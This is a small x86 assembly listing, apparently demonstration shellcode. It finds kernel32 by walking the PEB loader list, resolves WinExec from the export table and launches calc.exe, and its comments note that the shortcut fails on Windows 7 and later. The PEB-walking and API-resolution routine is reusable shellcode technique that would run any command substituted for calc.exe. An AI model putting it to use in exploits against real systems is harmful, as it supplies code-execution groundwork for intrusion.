; legacy_initorder: XP-era shortcut that assumes the 2nd entry of
; InInitializationOrderModuleList is kernel32. True on XP; on Windows 7+
; that slot holds kernelbase, which has no WinExec export.
bits 32
start:
    cld
    xor eax, eax
    mov eax, [fs:eax+0x30]      ; PEB
    mov eax, [eax+0x0C]         ; Ldr
    mov esi, [eax+0x1C]         ; 1st init-order entry (ntdll)
    lodsd                       ; eax -> 2nd entry
    mov ebx, [eax+0x08]         ; its DllBase ("kernel32")
    mov edx, [ebx+0x3C]
    mov edx, [ebx+edx+0x78]
    add edx, ebx                ; export directory
    mov ecx, [edx+0x18]         ; NumberOfNames
.next:
    jecxz .fail
    dec ecx
    mov edi, [edx+0x20]
    add edi, ebx
    mov edi, [edi+ecx*4]
    add edi, ebx
    push ecx
    call .str
    db "WinExec", 0
.str:
    pop esi
    mov ecx, 8
    repe cmpsb
    pop ecx
    jne .next
    mov edi, [edx+0x24]
    add edi, ebx
    movzx ecx, word [edi+ecx*2]
    mov edi, [edx+0x1C]
    add edi, ebx
    mov eax, [edi+ecx*4]
    add eax, ebx
    push 1
    call .cmd
    db "calc.exe", 0
.cmd:
    call eax                    ; WinExec("calc.exe", 1)
    ret
.fail:
    ret
